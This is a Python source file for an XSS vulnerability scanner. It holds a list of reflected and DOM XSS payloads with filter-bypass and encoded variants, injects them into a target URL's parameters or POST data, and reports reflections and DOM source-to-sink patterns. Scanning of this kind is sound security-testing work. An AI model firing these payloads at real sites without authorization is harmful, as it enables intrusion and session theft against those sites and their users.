#!/usr/bin/env python3
"""
🌐 XSS Hunter | XSS漏洞检测工具
Author: Henry
Detects Reflected XSS, DOM-based XSS, and Stored XSS indicators
"""

import requests
import re
import argparse
import hashlib
import random
import string
import json
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse
from datetime import datetime
from html.parser import HTMLParser

try:
    from colorama import Fore, Style, init
    init(autoreset=True)
    HAS_COLOR = True
except ImportError:
    HAS_COLOR = False
    class Fore:
        RED = GREEN = YELLOW = CYAN = MAGENTA = WHITE = RESET = ''
    class Style:
        BRIGHT = RESET_ALL = ''


class XSSPayloads:
    """XSS payload database"""

    REFLECTED = [
        # Basic
        '<script>alert(1)</script>',
        '<img src=x onerror=alert(1)>',
        '<svg onload=alert(1)>',
        '<body onload=alert(1)>',
        '<input onfocus=alert(1) autofocus>',
        '<marquee onstart=alert(1)>',
        '<details open ontoggle=alert(1)>',
        '<video><source onerror=alert(1)>',
        '<audio src=x onerror=alert(1)>',
        '<iframe src="javascript:alert(1)">',

        # Event handlers
        '" onmouseover="alert(1)"',
        "' onmouseover='alert(1)'",
        '" onclick="alert(1)"',
        '" onfocus="alert(1)" autofocus="',
        '" onblur="alert(1)" autofocus=""',
        '" onmouseover=alert(1) "',
        "'-alert(1)-'",
        '";alert(1);//',

        # Encoded
        '<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>',
        '<img src=x onerror=\\x61\\x6c\\x65\\x72\\x74\\x28\\x31\\x29>',
        '%3Cscript%3Ealert(1)%3C/script%3E',
        '&#60;script&#62;alert(1)&#60;/script&#62;',

        # Filter bypass
        '<ScRiPt>alert(1)</ScRiPt>',
        '<script>alert(String.fromCharCode(49))</script>',
        '<img """><script>alert(1)</script>">',
        '<svg/onload=alert(1)>',
        '<img src=x onerror=alert`1`>',
        'javascript:alert(1)',
        'data:text/html,<script>alert(1)</script>',
        '<math><mtext></mtext><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>">',
        '<a href="javas&#99;ript:alert(1)">click</a>',
    ]

    DOM_BASED = [
        '"><img src=x onerror=alert(document.domain)>',
        "'-alert(document.domain)-'",
        'javascript:alert(document.cookie)',
        '#<script>alert(1)</script>',
        '#"><img src=x onerror=alert(1)>',
    ]

    @staticmethod
    def generate_canary():
        """Generate a unique canary string"""
        return 'xss' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))


class DOMAnalyzer(HTMLParser):
    """Analyze DOM for XSS-prone sinks and sources"""

    XSS_SOURCES = [
        'document.URL', 'document.documentURI', 'document.referrer',
        'document.baseURI', 'location', 'location.href', 'location.search',
        'location.hash', 'window.name', 'document.cookie',
    ]

    XSS_SINKS = [
        'document.write', 'document.writeln', 'innerHTML', 'outerHTML',
        'eval', 'setTimeout', 'setInterval', 'Function',
        'insertAdjacentHTML', 'onevent', 'jQuery.html',
        '$.html', '.html(',
    ]

    def __init__(self):
        super().__init__()
        self.scripts = []
        self.findings = []

    def handle_starttag(self, tag, attrs):
        # Check for inline event handlers
        for name, value in attrs:
            if name.startswith('on'):
                self.findings.append({
                    'type': 'inline_event',
                    'tag': tag,
                    'event': name,
                    'value': value,
                })

        # Check for javascript: URLs
        for name, value in attrs:
            if value and 'javascript:' in value.lower():
                self.findings.append({
                    'type': 'javascript_url',
                    'tag': tag,
                    'attr': name,
                    'value': value,
                })

    def handle_data(self, data):
        if '<script' in data.lower() or 'function' in data:
            self.scripts.append(data)

    def analyze(self, html):
        """Analyze HTML for DOM XSS patterns"""
        self.feed(html)

        for script in self.scripts:
            for source in self.XSS_SOURCES:
                if source in script:
                    for sink in self.XSS_SINKS:
                        if sink in script:
                            self.findings.append({
                                'type': 'dom_xss',
                                'source': source,
                                'sink': sink,
                                'snippet': script[:200],
                            })

        return self.findings


class XSSScanner:
    """Main XSS Scanner"""

    def __init__(self, url, method='GET', data=None, cookies=None,
                 headers=None, timeout=10, verbose=False):
        self.url = url
        self.method = method.upper()
        self.data = data
        self.cookies = self._parse_cookies(cookies)
        self.headers = headers or {}
        self.timeout = timeout
        self.verbose = verbose
        self.vulnerabilities = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        })
        if self.cookies:
            self.session.cookies.update(self.cookies)
        self.session.headers.update(self.headers)

    def _parse_cookies(self, cookie_str):
        if not cookie_str:
            return {}
        cookies = {}
        for item in cookie_str.split(';'):
            if '=' in item:
                k, v = item.strip().split('=', 1)
                cookies[k] = v
        return cookies

    def _log(self, msg, color='WHITE'):
        if HAS_COLOR:
            c = getattr(Fore, color, '')
            print(f"{c}{msg}{Style.RESET_ALL}")
        else:
            print(msg)

    def _get_params(self):
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        return {k: v[0] for k, v in params.items()}

    def _inject_param(self, param_name, payload):
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        params[param_name] = [payload]
        new_query = urlencode(params, doseq=True)
        return urlunparse(parsed._replace(query=new_query))

    def _check_reflection(self, payload, response_text, param):
        """Check if payload is reflected in response"""
        # Direct reflection
        if payload in response_text:
            return 'direct'

        # Partial reflection (some chars encoded)
        decoded_payloads = [
            payload.replace('<', '&lt;').replace('>', '&gt;'),
            payload.replace('<', '&#60;').replace('>', '&#62;'),
            payload.replace('"', '&quot;').replace("'", '&#39;'),
        ]
        for decoded in decoded_payloads:
            if decoded in response_text:
                return 'encoded'

        # Check if the parameter value appears unencoded
        clean_payload = re.sub(r'[<>"\']', '', payload)
        if clean_payload and clean_payload in response_text and len(clean_payload) > 3:
            return 'partial'

        return None

    def _check_context(self, payload, response_text):
        """Determine where the payload lands in HTML"""
        contexts = []

        # In script tag
        script_pattern = re.compile(r'<script[^>]*>(.*?)</script>', re.DOTALL | re.IGNORECASE)
        for match in script_pattern.finditer(response_text):
            if payload in match.group(1) or re.sub(r'[<>"\']', '', payload) in match.group(1):
                contexts.append('script_tag')

        # In attribute
        attr_pattern = re.compile(r'(\w+)\s*=\s*["\']([^"\']*?)' + re.escape(re.sub(r'[<>"\']', '', payload)) + r'([^"\']*?)["\']', re.IGNORECASE)
        if attr_pattern.search(response_text):
            contexts.append('html_attribute')

        # In HTML body
        body_pattern = re.compile(r'<body[^>]*>(.*?)</body>', re.DOTALL | re.IGNORECASE)
        if body_pattern.search(response_text):
            if payload in body_pattern.search(response_text).group(1):
                contexts.append('html_body')

        # In comment
        comment_pattern = re.compile(r'<!--(.*?)-->', re.DOTALL)
        for match in comment_pattern.finditer(response_text):
            if payload in match.group(1):
                contexts.append('html_comment')

        return contexts if contexts else ['unknown']

    def test_reflected(self, param):
        """Test for reflected XSS"""
        self._log(f"\n[*] Testing Reflected XSS on '{param}'...", 'CYAN')

        # Get baseline
        base_resp = self.session.get(self.url, timeout=self.timeout)
        if not base_resp:
            return

        for payload in XSSPayloads.REFLECTED:
            canary = XSSPayloads.generate_canary()
            test_payload = payload.replace('alert(1)', f'alert("{canary}")')

            test_url = self._inject_param(param, test_payload)
            try:
                if self.method == 'GET':
                    resp = self.session.get(test_url, timeout=self.timeout)
                else:
                    modified_data = self.data.replace(
                        f"{param}={parse_qs(urlparse(self.url).query).get(param, [''])[0]}",
                        f"{param}={test_payload}"
                    )
                    resp = self.session.post(self.url, data=modified_data, timeout=self.timeout)

                reflection = self._check_reflection(test_payload, resp.text, param)

                if reflection:
                    contexts = self._check_context(test_payload, resp.text)
                    vuln = {
                        'type': 'Reflected XSS',
                        'param': param,
                        'payload': test_payload,
                        'reflection': reflection,
                        'contexts': contexts,
                        'url': self.url,
                        'severity': 'HIGH' if 'direct' in reflection else 'MEDIUM',
                    }
                    self.vulnerabilities.append(vuln)
                    self._log(f"  🔴 Reflected XSS found!", 'RED')
                    self._log(f"     Payload: {test_payload[:80]}", 'YELLOW')
                    self._log(f"     Reflection: {reflection}", 'YELLOW')
                    self._log(f"     Context: {', '.join(contexts)}", 'YELLOW')
                    return True

            except requests.RequestException:
                continue

        return False

    def test_dom_xss(self):
        """Test for DOM-based XSS indicators"""
        self._log("\n[*] Analyzing DOM for XSS sources/sinks...", 'CYAN')

        try:
            resp = self.session.get(self.url, timeout=self.timeout)
            analyzer = DOMAnalyzer()
            findings = analyzer.analyze(resp.text)

            if findings:
                for finding in findings:
                    vuln = {
                        'type': 'DOM XSS Indicator',
                        'finding': finding['type'],
                        'detail': finding,
                        'url': self.url,
                        'severity': 'MEDIUM',
                    }
                    self.vulnerabilities.append(vuln)

                    if finding['type'] == 'dom_xss':
                        self._log(f"  🟡 DOM XSS: {finding['source']} -> {finding['sink']}", 'YELLOW')
                    elif finding['type'] == 'inline_event':
                        self._log(f"  🟡 Inline event: <{finding['tag']} {finding['event']}>", 'YELLOW')
                    elif finding['type'] == 'javascript_url':
                        self._log(f"  🟡 javascript: URL in <{finding['tag']}>", 'YELLOW')

        except requests.RequestException as e:
            self._log(f"  [-] Error: {e}", 'RED')

    def test_stored(self, url, param, check_url=None):
        """Test for stored XSS (requires manual verification)"""
        self._log(f"\n[*] Testing Stored XSS on '{param}'...", 'CYAN')

        canary = XSSPayloads.generate_canary()
        payload = f'<img src=x onerror=alert("{canary}")>'

        try:
            if self.method == 'POST':
                data = {param: payload}
                resp = self.session.post(url, data=data, timeout=self.timeout)
            else:
                test_url = self._inject_param(param, payload)
                resp = self.session.get(test_url, timeout=self.timeout)

            self._log(f"  [*] Payload submitted with canary: {canary}", 'CYAN')
            self._log(f"  [*] Check {check_url or url} for execution", 'CYAN')

            # If check_url provided, verify
            if check_url:
                verify = self.session.get(check_url, timeout=self.timeout)
                if canary in verify.text:
                    vuln = {
                        'type': 'Stored XSS',
                        'param': param,
                        'payload': payload,
                        'url': url,
                        'severity': 'CRITICAL',
                    }
                    self.vulnerabilities.append(vuln)
                    self._log(f"  🔴 Stored XSS confirmed!", 'RED')
                    return True

        except requests.RequestException as e:
            self._log(f"  [-] Error: {e}", 'RED')

        return False

    def scan(self):
        """Run full XSS scan"""
        print(f"\n{'='*60}")
        print(f"🌐 XSS Hunter Scanner")
        print(f"{'='*60}")
        print(f"  Target  : {self.url}")
        print(f"  Method  : {self.method}")
        print(f"  Started : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"{'='*60}")

        params = self._get_params()
        if not params:
            self._log("\n[-] No parameters found in URL", 'RED')
            self._log("[*] Running DOM analysis only...", 'YELLOW')
        else:
            self._log(f"\n[*] Found parameters: {', '.join(params.keys())}", 'CYAN')

            for param in params:
                self.test_reflected(param)

        # Always test DOM
        self.test_dom_xss()

        self._print_report()

    def _print_report(self):
        print(f"\n{'='*60}")
        print(f"📊 XSS Scan Report")
        print(f"{'='*60}")

        if self.vulnerabilities:
            print(f"\n  🔴 Found {len(self.vulnerabilities)} potential XSS:\n")
            for i, v in enumerate(self.vulnerabilities, 1):
                print(f"  {i}. [{v['severity']}] {v['type']}")
                if 'param' in v:
                    print(f"     Parameter: {v['param']}")
                if 'payload' in v:
                    print(f"     Payload  : {v['payload'][:80]}")
                if 'contexts' in v:
                    print(f"     Context  : {', '.join(v['contexts'])}")
                if 'finding' in v:
                    print(f"     Finding  : {v['finding']}")
                print()
        else:
            print(f"\n  🟢 No XSS vulnerabilities found.")

        print(f"{'='*60}\n")

    def save_report(self, filename):
        report = {
            'url': self.url,
            'timestamp': datetime.now().isoformat(),
            'vulnerabilities': self.vulnerabilities,
        }
        with open(filename, 'w') as f:
            json.dump(report, f, indent=2)
        self._log(f"[+] Report saved to {filename}", 'GREEN')


def main():
    parser = argparse.ArgumentParser(description="🌐 XSS Hunter Scanner")
    parser.add_argument("-u", "--url", required=True, help="Target URL")
    parser.add_argument("-m", "--method", default="GET", choices=["GET", "POST"])
    parser.add_argument("-d", "--data", help="POST data")
    parser.add_argument("-c", "--cookies", help="Cookies")
    parser.add_argument("--timeout", type=int, default=10, help="Timeout")
    parser.add_argument("-v", "--verbose", action="store_true")
    parser.add_argument("--report", help="Save report (JSON)")
    args = parser.parse_args()

    scanner = XSSScanner(
        url=args.url,
        method=args.method,
        data=args.data,
        cookies=args.cookies,
        timeout=args.timeout,
        verbose=args.verbose,
    )
    scanner.scan()

    if args.report:
        scanner.save_report(args.report)


if __name__ == "__main__":
    main()
